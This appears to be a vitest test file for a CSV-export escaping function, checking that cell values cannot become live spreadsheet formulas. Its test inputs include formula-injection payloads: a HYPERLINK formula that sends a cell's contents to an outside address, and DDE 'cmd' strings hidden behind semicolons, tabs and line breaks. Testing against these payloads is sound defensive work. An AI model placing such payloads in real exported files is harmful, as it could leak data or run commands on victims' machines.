import { describe, expect, it } from 'vitest';
import { csvCell } from '../../src/db/event-export.js';

describe('csvCell', () => {
  it.each([
    ['plain text', 'plain text'],
    ['a,b', '"a,b"'],
    ['say "hi"', '"say ""hi"""'],
    ['two\nlines', '"two\nlines"'],
    [undefined, ''],
    [443, '443'],
  ])('writes %j as %j', (value, cell) => {
    expect(csvCell(value)).toBe(cell);
  });

  it.each([
    '=HYPERLINK("http://203.0.113.9/?"&A1,"x")',
    "+cmd|' /C calc'!A0",
    '-2+3',
    '@SUM(A1)',
    '\t=1+1',
    '\r=1+1',
    '\n=1+1',
  ])('gives a spreadsheet no formula to run: %j', (value) => {
    expect(csvCell(value)).toMatch(/^"?'/);
  });

  /**
   * The cells that a spreadsheet reads in a file whose cells it takes to be divided by
   * `divider`, as Excel does with `;` in the languages that write decimals with a comma: a
   * quote only begins a cell, and a line break outside one ends the row.
   */
  function cellsBy(divider: string, file: string): string[] {
    const cells: string[] = [];
    let at = 0;
    while (at < file.length) {
      let cell = '';
      if (file[at] === '"') {
        const end = /"(?!")/.exec(file.slice(at + 1).replaceAll('""', '\u0000\u0000'));
        const close = end === null ? file.length : at + 1 + end.index;
        cell = file.slice(at + 1, close).replaceAll('""', '"');
        at = close + 1;
      }
      const rest = file.slice(at);
      const next = rest.search(new RegExp(`[${divider}\\r\\n]`));
      cells.push(cell + (next === -1 ? rest : rest.slice(0, next)));
      at = next === -1 ? file.length : at + next + 1;
    }
    return cells;
  }

  it.each([
    "a;=cmd|'/C calc'!A0;b",
    'x;+1+1;y',
    'x;-2+3',
    'x;@SUM(A1)',
    "x\t=cmd|'/C calc'!A0",
    "the journal says\n=cmd|'/C calc'!A0",
    'a\r\n+1',
    ';;=1+1',
  ])('gives none to one that divides the cells by ; or by tabs: %j (S18-S31 review)', (value) => {
    // As a line of the file has it: between other cells, with commas.
    const line = `2026-12-22T10:00:00.000Z,web-01,${csvCell(value)},failure\r\n`;
    for (const divider of [';', '\t', ',']) {
      for (const cell of cellsBy(divider, line)) expect(cell).not.toMatch(/^[=+\-@]/);
    }
  });

  it('changes nothing else of a value with those marks', () => {
    expect(csvCell('text/html; q=0.9;level=1')).toBe('text/html; q=0.9;level=1');
    expect(csvCell('a;b\tc')).toBe('a;b\tc');
  });
});
